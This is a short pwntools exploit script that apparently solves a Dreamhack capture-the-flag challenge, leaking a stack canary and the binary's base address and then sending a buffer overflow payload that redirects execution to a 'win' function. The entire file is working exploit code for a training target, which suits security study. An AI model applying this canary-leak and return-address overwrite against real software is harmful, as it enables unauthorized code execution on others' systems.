from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 9697
r = remote(HOST, PORT)


def wr(sz, data):
    r.sendlineafter(b'> ', b'1')
    r.sendlineafter(b'64)\n', str(sz).encode())
    r.sendafter(b':\n', data)

def rd():
    r.sendlineafter(b'> ', b'2')

def enable():
    r.sendlineafter(b'> ', b'3')

def submit(data):
    r.sendlineafter(b'> ', b'4')
    r.sendafter(b':\n', data)

wr(64, b'A'*64)

enable()
rd()

r.recvuntil(b'""""""""')
r.recv(8)
canary = u64(r.recv(8))

r.recv(24)
binary = u64(r.recv(8))-0x1bc7

print(hex(canary))
print(hex(binary))

win=binary+0x1309

payload = b'A'*0x88 + p64(canary) + p64(0) + p64(win)
submit(payload.ljust(512,b'\x00'))

r.interactive()